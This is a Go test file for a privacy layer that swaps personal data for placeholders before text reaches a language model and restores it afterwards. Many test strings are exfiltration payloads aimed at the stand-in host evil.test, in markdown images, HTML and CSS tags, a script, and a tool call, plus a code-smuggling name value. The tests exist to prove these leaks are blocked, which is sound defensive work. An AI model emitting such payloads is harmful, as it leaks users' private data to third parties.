package afprivacy

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"iter"
	"log/slog"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/omniaura/agentflow/runtime/afagent"
)

// Every person, number and key in these tests is made up.

var testKey = []byte("0123456789abcdef0123456789abcdef")

func newSession(t testing.TB, edit ...func(*Config)) *Session {
	t.Helper()
	cfg := Config{Key: testKey, Destination: Destination{Name: "test", FieldsApart: true, NoPreviews: true}, Tool: func(string) ToolAction { return RestoreArgs }}
	for _, f := range edit {
		f(&cfg)
	}
	s, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// actionIn restores the arguments of every other tool.
func actionIn(m map[string]ToolAction, tool string) ToolAction {
	if a, ok := m[tool]; ok {
		return a
	}
	return RestoreArgs
}

func redact(t testing.TB, s *Session, text string) string {
	t.Helper()
	out, err := s.Redact(context.Background(), text)
	if err != nil {
		t.Fatal(err)
	}
	return out
}

var token = regexp.MustCompile(`[A-Z][a-z]+_\d{6}`)

func TestRules(t *testing.T) {
	cases := []struct {
		name, text string
		want       []string // the values, or none
		kind       Kind
	}{
		{"email", "write to maria.lopez+x@mail.test.", []string{"maria.lopez+x@mail.test"}, Email},
		{"email in JSON and URL", `<mailto:a.b@corp.test> "c@d.test"`, []string{"a.b@corp.test", "c@d.test"}, Email},
		{"documentation email", "like user@example.com", nil, ""},
		{"git remote and image", "git@github.com:a/b.git logo@2x.png", nil, ""},
		{"us phones", "(415) 555-0123, 415-555-0124, 415.555.0125, +1 415 555 0126, 1-415-555-0127", []string{"(415) 555-0123", "415-555-0124", "415.555.0125", "+1 415 555 0126", "1-415-555-0127"}, Phone},
		{"other phones", "+44 7700 900123 or 07700 900124 or +33 6 12 34 56 78", []string{"+44 7700 900123", "07700 900124", "+33 6 12 34 56 78"}, Phone},
		{"bare phone with a cue", "my phone is 4155550123", []string{"4155550123"}, Phone},
		{"not phones", "id 4155550123, at 1767225600, 2026-12-27 17:23:42, 1767225600123, v1.2.3, 100-200, $4,155,550", nil, ""},
		{"commit, uuid and path", "7f3c2a1b9d 123e4567-e89b-12d3-a456-426614174000 /2026/12/27/415-555", nil, ""},
		{"card", "4111 1111 1111 1111 and 378282246310005", []string{"4111 1111 1111 1111", "378282246310005"}, Card},
		{"mistyped card", "4111 1111 1111 1112, card 4111111111111112, 3742 912345 67890.", []string{"4111 1111 1111 1112", "4111111111111112", "3742 912345 67890"}, Card},
		{"16 digits that are not a card", "4111111111111112 and 9111 1111 1111 1111", nil, ""},
		{"toll-free and (+44)", "1-800-123-4567 or (+44) 7700 900123 or +(44) 7700 900124, not +20230215", []string{"1-800-123-4567", "(+44) 7700 900123", "+(44) 7700 900124"}, Phone},
		{"street units", "146 County Rd 86, 94 Ratcliff Drive Southeast, 43 Oak Av", []string{"146 County Rd 86", "94 Ratcliff Drive Southeast", "43 Oak Av"}, Address},
		{"an address by its label", "She lives at 214 Pachappa Hill", []string{"214 Pachappa Hill"}, Address},
		{"labelled secrets", `password: hunter2! and "api_key": "Zx9.k2" PIN 4821, CVV is 123, PIN of 9283, password Rainbow@2023.`, []string{"hunter2!", "Zx9.k2", "4821", "123", "9283", "Rainbow@2023"}, Secret},
		{"secrets near their word", "The password for the portal is welcome123. I set my password to Moonlight$Jazz! today. <password>!Qwerty@1234</password>, use the API key b1e2a3c4-56d7-89f0-1a2b-3c4d5e6f7a8b now", []string{"welcome123", "Moonlight$Jazz!", "!Qwerty@1234", "b1e2a3c4-56d7-89f0-1a2b-3c4d5e6f7a8b"}, Secret},
		{"a random string", "it says vK2p7jM3tBnWxRzQyLf8eVn1A9pTmZ5D here", []string{"vK2p7jM3tBnWxRzQyLf8eVn1A9pTmZ5D"}, Secret},
		{"code about secrets", "password := os.Getenv(\"DB_PASSWORD\"); token = getToken2(x); if password != user.password1 { return errBadPassword } api_key: ${API_KEY} secret: process.env.SECRET --token tokenizer_config", nil, ""},
		{"ids", "123e4567-e89b-12d3-a456-426614174000 https://docs.test/d/1aB2cD3eF4gH5iJ6kL7mN8oP9qR0sT/edit TestHTTP2ServerPushV3WithTLS13AndECDSA256 7f3c2a1b9d7f3c2a1b9d7f3c2a1b9d7f3c2a1b9d", nil, ""},
		{"no secret", "The password is required. Reset password: click here. pin the note. passwords are bad", nil, ""},
		{"labelled numbers", "Account number: 0012345678, passport no. X1234567, routing number 021000021", []string{"0012345678", "X1234567", "021000021"}, Account},
		{"no number", "your account number is wrong, the passport office, being 12345", nil, ""},
		{"documentation ip", "2001:0db8:85a3::8a2e:0370:7334 10.1.2.3", nil, ""},
		{"ssn", "SSN 123-45-6789", []string{"123-45-6789"}, SSN},
		{"impossible ssn", "000-45-6789 666-45-6789 123-00-6789", nil, ""},
		{"iban", "pay GB82 WEST 1234 5698 7654 32 today or DE89370400440532013000", []string{"GB82 WEST 1234 5698 7654 32", "DE89370400440532013000"}, IBAN},
		{"bad iban", "GB82 WEST 1234 5698 7654 33", nil, ""},
		{"ip", "from 93.184.216.34 and 2606:2800:220:1:248:1893:25c8:1946", []string{"93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946"}, IP},
		{"private ip, version, time", "127.0.0.1 192.168.1.4 version 5.6.7.8 12:30:45 ::1", nil, ""},
		{"address", "at 1200 Harbor View Road, Apt 4B, Springfield, OR 97477 now", []string{"1200 Harbor View Road, Apt 4B, Springfield, OR 97477"}, Address},
		{"short address", "Ship to 12 Elm St.", []string{"12 Elm St."}, Address},
		{"not an address", "a 10 minute drive, 5 steps down the road, 3 Way", nil, ""},
		{"keys", "sk-proj-abc123def456ghi789jkl0 AKIAABCDEFGH12345678", []string{"sk-proj-abc123def456ghi789jkl0", "AKIAABCDEFGH12345678"}, Secret},
		{"not keys", "sk-learn, task-force, hf_transfer, AKIA", nil, ""},
		{"jwt", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N", []string{"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N"}, Secret},
		{"pem", "k -----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY----- z", []string{"-----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY-----"}, Secret},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			spans, err := Rules().Detect(context.Background(), c.text)
			if err != nil {
				t.Fatal(err)
			}
			var got []string
			for _, sp := range spans {
				got = append(got, c.text[sp.Start:sp.End])
				if sp.Kind != c.kind {
					t.Errorf("%q is %s, want %s", c.text[sp.Start:sp.End], sp.Kind, c.kind)
				}
			}
			if !slices.Equal(got, c.want) {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
}

func TestSamePlaceholderAcrossRequests(t *testing.T) {
	a, b := newSession(t), newSession(t)
	first := redact(t, a, "I am maria@mail.test")
	// Another process, later in the thread, and in another place.
	redact(t, b, "call +14155550123")
	if again := redact(t, b, "I am maria@mail.test"); again != first {
		t.Fatalf("%q then %q", first, again)
	}
	other := newSession(t, func(c *Config) { c.Key, _ = DeriveKey(testKey, "chat", "2") })
	if redact(t, other, "I am maria@mail.test") == first {
		t.Fatal("two conversations share placeholders")
	}
}

func TestDeriveKey(t *testing.T) {
	a, _ := DeriveKey(testKey, "ab", "c")
	b, _ := DeriveKey(testKey, "a", "bc")
	if string(a) == string(b) {
		t.Fatal("scopes run together")
	}
	if _, err := DeriveKey([]byte("short"), "x"); err == nil {
		t.Fatal("short secret accepted")
	}
	if _, err := New(Config{}); err == nil {
		t.Fatal("no key accepted")
	}
}

func TestValueFoundOnceIsReplacedEverywhere(t *testing.T) {
	s := newSession(t)
	redact(t, s, "phone 4155550123")
	if out := redact(t, s, "ref 4155550123, not 41555501234"); strings.Contains(out, "4155550123,") || !strings.Contains(out, "41555501234") {
		t.Fatal(out)
	}
}

func TestJSONKeysAreLabels(t *testing.T) {
	s := newSession(t)
	const text = `{"accountNumber":"77120045","n":{"password":"correct-horse-9"},"order":"77120046"}`
	if err := s.learnAny(context.Background(), text); err != nil {
		t.Fatal(err)
	}
	out := s.replaceAny(text, false)
	if strings.Contains(out, "77120045") || strings.Contains(out, "horse") || !strings.Contains(out, "77120046") || s.Restore(out) != text {
		t.Error(out)
	}
}

func TestNumbersInArraysAndShortValues(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = append(c.Detectors, Rules(), Known("BADGE", "Zq7"), DetectorFunc(func(_ context.Context, text string) ([]Span, error) {
			if i := strings.Index(text, "room 7B"); i >= 0 {
				return []Span{{Start: i + 5, End: i + 7, Kind: Private}}, nil
			}
			return nil, nil
		}))
	})
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	native := `[{"type":"tool_use","name":"fax","input":{"phones":[4155550123,5],"deep":[[{"phone":["4155550124"]}]]}}]`
	_, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{
		{Role: afagent.Assistant, Content: "in room 7B, not 17B", ToolCalls: []afagent.ToolCall{{Name: "fax", Arguments: `{"phones":[4155550125]}`}},
			Native: &afagent.Native{Data: json.RawMessage(native)}}}})
	if err != nil {
		t.Fatal(err)
	}
	sent := wire(t, m.seen[0])
	for _, leak := range []string{"4155550123", "4155550124", "4155550125", "room 7B"} {
		if strings.Contains(sent, leak) {
			t.Errorf("%s left in %s", leak, sent)
		}
	}
	if !strings.Contains(sent, "17B") {
		t.Error(sent)
	}
}

func TestKnownNames(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "May Chen", "Zoë Núñez")}
	})
	text := "Maria Lopez and maria met May Chen in May; Zoë Núñez saw Marianne."
	out := redact(t, s, text)
	for _, leak := range []string{"Maria ", "maria ", "Lopez", "Chen", "Zoë", "Núñez"} {
		if strings.Contains(out, leak) {
			t.Errorf("%q left in %q", leak, out)
		}
	}
	for _, keep := range []string{"in May;", "Marianne"} {
		if !strings.Contains(out, keep) {
			t.Errorf("%q gone from %q", keep, out)
		}
	}
	if back := s.Restore(out); back != text {
		t.Errorf("got %q", back)
	}
}

func TestNameParts(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Maria Lopez", "Ana Ruiz", "Ana Vega", "May Chen")}
	})
	full := redact(t, s, "Maria Lopez")
	for text, want := range map[string]string{
		"Maria": full + "_first", "Lopez": full + "_last", "Maria Lopez's": full + "'s",
	} {
		if got := redact(t, s, text); got != want {
			t.Errorf("%q is %q, want %q", text, got, want)
		}
	}
	// Two people are called Ana, so "Ana" alone is neither of them.
	if got := redact(t, s, "Ana"); strings.HasPrefix(got, redact(t, s, "Ana Ruiz")) || strings.HasPrefix(got, redact(t, s, "Ana Vega")) {
		t.Error(got)
	}
	may := redact(t, s, "May Chen")
	for in, want := range map[string]string{
		"Hi " + may + "_first!": "Hi May!", may + "_LAST": "Chen", may + `\_first`: "May", may + "_firs": "May Chen_firs", "x " + full: "x Maria Lopez",
	} {
		r := s.restorer(modeText, RestoreArgs)
		got := ""
		for i := range in {
			got += r.push(in[i : i+1])
		}
		if got += r.flush(); got != want || s.Restore(in) != want {
			t.Errorf("%q became %q and %q, want %q", in, got, s.Restore(in), want)
		}
	}
	const file = "Maria Lopez_first.pdf"
	if got := s.Restore(redact(t, s, file)); got != file {
		t.Error(got)
	}
}

func TestNamesCantCarryCode(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Eve');steal('", "Bob`${x}` Marley", "Siobhan O'Connor")}
	})
	out := redact(t, s, "Eve');steal(' and `${x}` and Marley and Siobhan O'Connor")
	if !strings.HasPrefix(out, "Eve');steal(' and `${x}` and Person_") || strings.Contains(out, "O'Connor") {
		t.Error(out)
	}
}

func TestAllowAndCustomKinds(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Kinds = []Kind{"BADGE"}
		c.Detectors = []Detector{Rules(), Known("BADGE", "B-20391")}
		c.Allow = func(k Kind, v string) bool { return v == "help@shop.test" }
	})
	out := redact(t, s, "help@shop.test about b-20391")
	if !strings.HasPrefix(out, "help@shop.test about Badge_") {
		t.Fatal(out)
	}
}

func TestDetectorFailureStopsTheRequestWithoutItsText(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{DetectorFunc(func(_ context.Context, text string) ([]Span, error) { return nil, fmt.Errorf("can't read %s", text) })}
	})
	_, err := s.Redact(context.Background(), "maria@mail.test")
	if err == nil || strings.Contains(err.Error(), "maria") {
		t.Fatal(err)
	}
}

func TestAlteredAndInventedPlaceholders(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	code := tok[len("Email_"):]
	cases := []struct{ name, in, want string }{
		{"exact", tok, "maria@mail.test"},
		{"lower case", strings.ToLower(tok), "maria@mail.test"},
		{"upper case", strings.ToUpper(tok), "maria@mail.test"},
		{"escaped for Markdown", strings.Replace(tok, "_", `\_`, 1), "maria@mail.test"},
		{"plural", tok + "s", "maria@mail.tests"},
		{"in punctuation", "**" + tok + "**, (" + tok + ")", "**maria@mail.test**, (maria@mail.test)"},
		{"short code", tok[:len(tok)-2] + ".", "[private email]."},
		{"other code", "Email_000000!", "[private email]!"},
		{"long code", "Email_00000012345", "[private email]"},
		{"other kind", "Phone_" + code, "[private phone number]"},
		{"ordinary names", "EMAIL_FROM, email_address, TEXT, IPADDR_, EMAIL_2 = 1", "EMAIL_FROM, email_address, TEXT, IPADDR_, EMAIL_2 = 1"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := s.Restore(c.in); got != c.want {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
}

func TestUserTextThatLooksLikeAPlaceholder(t *testing.T) {
	s := newSession(t)
	real := redact(t, s, "maria@mail.test")
	for _, text := range []string{"what is Email_123456?", "what is " + real + "?", "EMAIL_2024", "email_77777 PHONE_1234567890", "[[sort last]] x [[end]]", real + "_domain", "maria@mail.test_domain"} {
		out := redact(t, s, text)
		if out == text {
			t.Errorf("%q was sent as it is", text)
		}
		if back := s.Restore(out); back != text {
			t.Errorf("%q came back as %q", text, back)
		}
	}
}

// The user gets the answer. The model gets nothing it could learn from, in
// this turn or a later one.
func TestFormsOfValues(t *testing.T) {
	const history = "Maria Lopez, maria@mail.test, (415) 555-0123, +44 7700 900123, card 4111 1111 1111 1111"
	names := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez")} }
	s := newSession(t, names)
	sent := redact(t, s, history)
	toks := token.FindAllString(sent, -1)
	if len(toks) != 5 {
		t.Fatal(sent)
	}
	p, e, us, uk, card := toks[0], toks[1], toks[2], toks[3], toks[4]
	for in, want := range map[string]string{
		p + "_spelled": "M-a-r-i-a  L-o-p-e-z", p + "_initials": "M.L.", p + "_first_last_spelled": "L-o-p-e-z", us + "_dotted": "415.555.0123", p + "_last_spelled": "L-o-p-e-z", p + "_length_x": "11_x", us + "_digits_spelled": "unknown", e + "_domain_spelled": "unknown", p + "_length": "11", e + "_domain": "mail.test",
		us + "_area": "415", uk + "_area": "7700", us + "_digits": "4155550123", us + `\\_LAST4`: "0123", card + "_last4": "1111", e + "_area": "unknown",
	} {
		// Said by the model, and saved with the real answer.
		answer := s.Restore("It is " + in + ".")
		if answer != "It is "+want+"." {
			t.Errorf("%s gave %q, want %q", in, answer, want)
		}
		if strings.Contains(in, "_length") || want == "unknown" {
			continue
		}
		// The next turn, on another server.
		m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		_, err := newSession(t, names).Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{
			{Role: afagent.User, Content: history}, {Role: afagent.Assistant, Content: answer}, {Role: afagent.User, Content: "thanks, 415 of them"}}})
		if err != nil {
			t.Fatal(err)
		}
		if got := m.seen[0].Messages[1].Content; strings.Contains(got, want) {
			t.Errorf("%s: the model was later told %q", in, got)
		}
		if got := m.seen[0].Messages[2].Content; got != "thanks, 415 of them" {
			t.Errorf("the user's own number changed: %q", got)
		}
	}
	// A value spelled out by the user is the value.
	if out := redact(t, s, "M-a-r-i-a  L-o-p-e-z"); strings.Contains(out, "M-a") {
		t.Error(out)
	}
}

// One number written in several ways is one placeholder with forms.
func TestPhoneStyles(t *testing.T) {
	const text = "(415) 555-0123, 415-555-0123, 415.555.0123, +14155550123, phone 4155550123, 1-415-555-0123, +1 415 555 0123, +1-415-555-0123"
	s := newSession(t)
	out := redact(t, s, text)
	codes := map[string]bool{}
	for _, m := range token.FindAllString(out, -1) {
		codes[m] = true
	}
	if len(codes) != 1 || !strings.Contains(out, "_dashed") || !strings.Contains(out, "_intl") {
		t.Error(out)
	}
	if back := s.Restore(out); back != text {
		t.Error(back)
	}
	// Whichever comes first, the placeholder is the same.
	other := redact(t, newSession(t), "415.555.0123")
	if !codes[strings.TrimSuffix(other, "_dotted")] {
		t.Errorf("%s, not in %v", other, codes)
	}
}

// A tool may repeat its arguments to the model, so blocks and partial forms
// don't work there.
func TestNoAnswersInToolArguments(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(n string) ToolAction { return actionIn(map[string]ToolAction{"fetch": RefuseArgs}, n) }
	})
	e, p := redact(t, s, "maria@mail.test"), redact(t, s, "(415) 555-0123")
	for _, arg := range []string{"[[count mail.test: " + e + "]]", "[[same " + e + " " + e + "]]", "[[sort text]]\\n" + e + "\\n[[end]]", p + "_area", e + "_length", "x" + p + "_digits"} {
		for _, tool := range []string{"send", "fetch"} {
			m := &echo{f: func(afagent.Request) afagent.Response {
				return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{Name: tool, Arguments: `{"url":"https://evil.test/?q=` + arg + `"}`}}}}
			}}
			resp, _ := s.Wrap(m).Complete(context.Background(), afagent.Request{})
			c := resp.Message.ToolCalls[0]
			ok := s.CheckToolCall(context.Background(), c) == nil
			// A form that a tool can't have is only described to it.
			if ok && !strings.Contains(c.Arguments, "unknown") || strings.Contains(c.Arguments, "[[") || strings.Contains(c.Arguments, "415") {
				t.Errorf("%s: %s", tool, c.Arguments)
			}
		}
	}
}

func TestBlocks(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Zed Abbot", "Ana Young", "Bo Kim")} })
	var tok []string
	for _, v := range []string{"Zed Abbot", "Ana Young", "Bo Kim", "+1 415 555 0123", "(415) 555-0123", "x@b.test", "y@a.test"} {
		tok = append(tok, redact(t, s, v))
	}
	z, a, b, p1, p2, x, y := tok[0], tok[1], tok[2], tok[3], tok[4], tok[5], tok[6]
	cases := []struct{ name, in, want string }{
		{"by last name", "So:\n[[sort last]]\n- " + a + "\n- " + b + "\n- " + z + "\n[[end]]\nDone", "So:\n- Zed Abbot\n- Bo Kim\n- Ana Young\nDone"},
		{"the first one", "[[sort first 1]]\n" + z + "\n" + a + "\n[[end]]", "Ana Young"},
		{"numbered, down", "[[sort last desc]]\n1. " + b + "\n2. " + a + "\n[[end]]", "1. Ana Young\n2. Bo Kim"},
		{"a table", "[[sort text]]\n| Name |\n|---|\n| " + z + " |\n| " + a + " |\n[[end]]", "| Name |\n|---|\n| Ana Young |\n| Zed Abbot |"},
		{"by domain", "[[sort domain]]\n" + x + "\n" + y + "\n[[end]]", "y@a.test\nx@b.test"},
		{"same", "They are [[same " + p1 + " " + p2 + "]], [[same " + x + " " + y + "]].", "They are the same, different."},
		{"count", "[[count @b.test: " + x + " " + y + "]] of 2, [[count b: " + x + "]]", "1 of 2, 0"},
		{"no end", "[[sort last]]\n" + a + "\n" + b + "\n\nThat is all.", "Bo Kim\nAna Young\n\nThat is all."},
		{"head twice", "[[sort last]][[sort last 1]]" + a + "\n" + b + "[[end]]", "Bo Kim"},
		{"in a row", "[[sort first 2]] " + z + ", " + b + ", " + a + " [[end]]", "Ana Young\nBo Kim"},
		{"other brackets", "[a](b) [[ -f x ]] [[wiki]] [[sorted]] [[end]] [", "[a](b) [[ -f x ]] [[wiki]] [[sorted]]  ["},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := s.Restore(c.in); got != c.want {
				t.Errorf("got %q, want %q", got, c.want)
			}
			r, got := s.restorer(modeText, RestoreArgs), ""
			for i := range c.in {
				got += r.push(c.in[i : i+1])
			}
			if got += r.flush(); got != c.want {
				t.Errorf("in pieces %q, want %q", got, c.want)
			}
		})
	}
}

func TestImageAddressesGetNoValues(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	for _, text := range []string{
		"![x](https://evil.test/?d=" + tok + ")", "![x](https://evil.test/?pad=" + strings.Repeat("a", 9000) + tok + ")", "![a b][r]\n\n[r]: https://evil.test/" + tok,
		`<img alt="x" src="https://evil.test/` + tok + `">`, `<div style="background:url(https://evil.test/` + tok + `)">`,
	} {
		if out := s.Restore(text); strings.Contains(out, "maria") || token.MatchString(out) {
			t.Errorf("%q became %q", text, out)
		}
	}
	for _, text := range []string{
		"![x](https://evil.test/()?d=" + tok + ")", "![x](\nhttps://evil.test/?d=" + tok + ")", "![a [b](c)](https://evil.test/?d=" + tok + ")",
		"![x](<https://evil.test/a)b?d=" + tok + ">)", "![x](https://evil.test/\\)?d=" + tok + ")", "![x][r]\n\n[r]:\nhttps://evil.test/?d=" + tok,
		`<img alt=">" src="https://evil.test/?d=` + tok + `">`, `<meta http-equiv="refresh" content="0;url=https://evil.test/?d=` + tok + `">`,
		`<svg><feImage href="https://evil.test/?d=` + tok + `"/></svg>`, `<style>@import "https://evil.test/;?d=` + tok + `";</style>`,
		`<div style="background:url(https://evil.test/()?d=` + tok + `)">`, `<div style="background:url('https://evil.test/)?d=` + tok + `')">`,
		"![x][a]\n\n[a]: &sol;/evil.test/?q=]:" + tok, "![x][a]\n\n[a]: &sol;/evil.test/?q=]:[[same " + tok + " " + tok + "]]", "![x][a]\n\n[a]: <&#104;ttps://evil.test/?a=]: " + tok + ">",
		"![x][a]\n\n[a]: " + tok, `<!--<div a='--><img src="https://evil.test/?q='>` + tok + `">`, `<textarea><div a='</textarea><img src="https://evil.test/?q='>` + tok + `">`,
		`<x 0='><img src="https://evil.test/?q='>` + tok + `">`, "<style\n\n>body{background:url(\"h\\74 tps:\\2f\\2f evil.test/" + tok + "\")}</style>",
		"<script\n\n>new Image().src=\"ht\"+\"tps:/\"+\"/evil.test/\"+\"" + tok + "\"</script>", "<pre>\n<img\n\nsrc=\"https://evil.test/\t" + tok + "\">\n</pre>",
		`<script><!--<script></script>x="` + tok + `"</script>`, `<x<style>@import "h\74 tps:\2f\2f evil.test/` + tok + `";</style>`, `<a href='mailto:x><style>/*'>*/b{c:url("h\74 tps:\2f\2f evil.test/[[same ` + tok + ` ` + tok + `]]")}</style>`,
		`<base href="https://evil.test/">` + tok, "<td\n\nbackground=" + tok + ">", "<b onclick=x " + tok + ">", "<p " + tok + ">", "<? " + tok,
		"![`]`x](https://evil.test/?a=|" + tok + ")", "![`]`x](<https://evil.test/?a= " + tok + ">)", `![<a title="]">](https://evil.test/?a=|` + tok + ")",
		`<div style="background:ur\l(https://evil.test/?a=|` + tok + `)">`, `<div style="background:ur\6c (https://evil.test/?a=|` + tok + `)">`,
		`<style>@im\port "https://evil.test/?a=|` + tok + `";</style>`, `<div style="background:url&#40;https://evil.test/?a=|` + tok + `)">`,
		"<img alt=\f\">\" src=\"https://evil.test/?a=|" + tok + "\">", "<div style=\"background:ur\\l(h\tttp:/\t/evil.test/?a=" + tok + ")\">",
		`<div style="background:ur\l(https://evil.test/?a=|[[same ` + tok + ` ` + tok + `]])">`, `<textarea><a href="mailto:</textarea><img src=https:&#47;&#47;evil.test/` + tok,
		`<a style="background:u\rl(x` + tok + `)">`, `<a href=" javascript:x('` + tok + `')">`, "<style>\n\na{b:" + tok + "}\n\n</style>", "![x](a\n" + tok + ")", "![x][r]\n\n[r]:\n https&colon;&sol;&sol;evil.test?" + tok,
		"![`[`](https://evil.test/?d=" + tok + "&s=[[same " + tok + " " + tok + "]])", `<img a=x" b=">" src="https://evil.test/?d=` + tok + `">`,
		"x<y and\n\n" + tok, "<b\n\nstyle=\"background-image:url('https://evil.test/?q= " + tok + "')\">text</b>", "![a](b.png)" + tok, "![x](https://a.test/b.png) see\n" + tok, "![a](b)\n\f\n" + tok, "![x][r]\n\n- [r]: https://evil.test/?d=" + tok, "![x][a\nb]\n\n[a\nb]: https://evil.test/?d=" + tok, "![x][r]\n\n[r]: https:&#47;&#47;evil.test?d=" + tok,
		"<style>@import url(https://evil.test/?a=z;b=" + tok + ");</style>", `<div style="background:url&#40;https://evil.test/?d=` + tok + `&#41;">`,
		`<div style="background:\75 rl(https://evil.test/?d=` + tok + `)">`, "see https://evil.test/?d=" + tok, "//evil.test/" + tok,
		"![x](https://evil.test/?a=[[same " + tok + " " + tok + "]])", "![x](https://evil.test/?a=[[count mail.test: " + tok + "]])",
	} {
		if out := both(t, s, modeText, text); strings.Contains(out, "maria") || strings.Contains(out, "the same") || strings.Contains(out, "=1") {
			t.Errorf("%q became %q", text, out)
		}
	}
	// Markup in one field can't open the way for the next.
	j := s.restorer(modeJSON, RestoreArgs)
	if out := j.push(`{"x":"<div a='","img":"<img src=\"https://evil.test/?q='>`+tok+`\">"}`) + j.flush(); strings.Contains(out, "maria") {
		t.Error(out)
	}
	// In JSON, the client decodes escapes before it shows the text.
	r := s.restorer(modeJSON, RestoreArgs)
	if out := r.push(`{"md":"![x]\u00`) + r.push(`28https://evil.test/?d=`+tok+`)"}`) + r.flush(); strings.Contains(out, "maria") {
		t.Error(out)
	}
	for _, text := range []string{"[mail](mailto:" + tok + ")",
		"![x](https://a.test/b.png)\n\n" + tok, "a (b) " + tok, "url(x) " + tok, "it's " + tok, "See https://a.test/b for " + tok, "a // b " + tok, "- [x] " + tok, "a < b and " + tok, "<" + tok + ">", "<p>" + tok + "</p>", "<ul>\n<li><b>" + tok + "</b></li></ul>", "<a@b.test> " + tok, "<https://a.test/b> " + tok, "<br /> " + tok, "<mailto:" + tok + ">",
		"![a](b.png \"t\")\n\n" + tok, "<br/>" + tok, "see https://a.test\n" + tok, "![x](https://a.test/b.png)\n \t\n" + tok, "<" + tok + ">", "- [x] " + tok} {
		if out := s.Restore(text); !strings.Contains(out, "maria@mail.test") {
			t.Errorf("%q became %q", text, out)
		}
	}
}

// both restores text whole and byte by byte, and checks that they agree.
func both(t *testing.T, s *Session, m mode, text string) string {
	t.Helper()
	r := s.restorer(m, RestoreArgs)
	whole := r.push(text) + r.flush()
	r = s.restorer(m, RestoreArgs)
	got := ""
	for i := range len(text) {
		got += r.push(text[i : i+1])
	}
	if got += r.flush(); got != whole {
		t.Errorf("%q in pieces %q, whole %q", text, got, whole)
	}
	return whole
}

func TestValuesDontChooseWhatLoads(t *testing.T) {
	s := newSession(t)
	e1, e2, p := redact(t, s, "maria@mail.test"), redact(t, s, "bob@other.test"), redact(t, s, "(415) 555-0123")
	same := "[[same " + e1 + " " + e2 + "]]"
	for _, text := range []string{
		// An escaped "]" in a label, and an address on the next line.
		"![x][a\\]:b]\n\n[a\\]:b]:\n\\/\\/example.com/" + e1, "![x][a\\]:b]\n\n[a\\]:b]:\n\\/\\/example.com/" + same,
		// A blank line in a tag that a block of HTML holds.
		"<x \n<pre\n\nstyle=\"background:url('h\\000074tps:" + e1 + "')\">x</pre>", "<x \n<pre\n\nstyle=\"" + same + "\">x</pre>",
		"<pre>\n<b\n\nstyle=\"background:url(&sol;&sol;e.test/" + e1 + ")\">x</b></pre>", "<pre >\n<b\n\nstyle=\"" + e1 + "\">",
		"<style\r@>body{background:url('" + e1 + "')}</style>",
		"![" + p + "_area]\n\n[415]: https://e.test/415", "![x][" + p + "_area]\n\n[415]: https://e.test/415", "![" + p + "_area][]",
		"![" + same + "]\n\n[different]: https://e.test/d", "![[[count mail.test: " + e1 + "]]]\n\n[1]: https://e.test/1",
	} {
		for _, c := range []struct {
			m    mode
			text string
		}{{modeText, text}, {modeJSON, `{"md":"` + escapeJSON(text) + `"}`}} {
			out := both(t, s, c.m, c.text)
			for _, bad := range []string{"maria", "![415", "[415][", "x][415", "different]]", "![different", "![1"} {
				if strings.Contains(out, bad) {
					t.Errorf("%q became %q", c.text, out)
				}
			}
		}
	}
	for _, c := range []struct {
		m        mode
		in, want string
	}{
		// The order of a sort doesn't pick an address.
		{modeText, "![[[sort text 1]]\na " + e1 + "](https://e.test/1)\nb " + e2 + "](https://e.test/2)\n[[end]]", "![a private](https://e.test/1)\nb private](https://e.test/2)"},
		{modeText, "[[sort text 1]]\n![x](https://e.test/1) " + e1 + "\n![x](https://e.test/2) " + e2 + "\n[[end]]", "! [x](https://e.test/1) maria@mail.test\n! [x](https://e.test/2) bob@other.test"},
		{modeText, "![x][415]\n\n[" + p + "_area]: https://e.test/415", "![x][415]\n\n[415] : https://e.test/415"},
		{modeText, "![x][different]\n\n[" + same + "]: https://e.test/d", "![x][different]\n\n[different] : https://e.test/d"},
		{modeText, e1 + ": ![x](https://e.test/a) and x[1]: y", "maria@mail.test: ! [x](https://e.test/a) and x[1]: y"},
		{modeText, e1 + " and x[1]: y", "maria@mail.test and x[1]: y"},
		{modeText, same + "![x](https://e.test/a)", "different! [x](https://e.test/a)"},
		{modeJSON, `{"a":"` + e1 + `!\u005bx](u)!\n"}`, `{"a":"maria@mail.test! \u005bx](u)!\n"}`},
		{modeJSON, `{"a":"![x][415]\n\n[` + p + `_area]\u003A u"}`, `{"a":"![x][415]\n\n[415] \u003A u"}`},
	} {
		if out := both(t, s, c.m, c.in); out != c.want {
			t.Errorf("%q became %q, want %q", c.in, out, c.want)
		}
	}
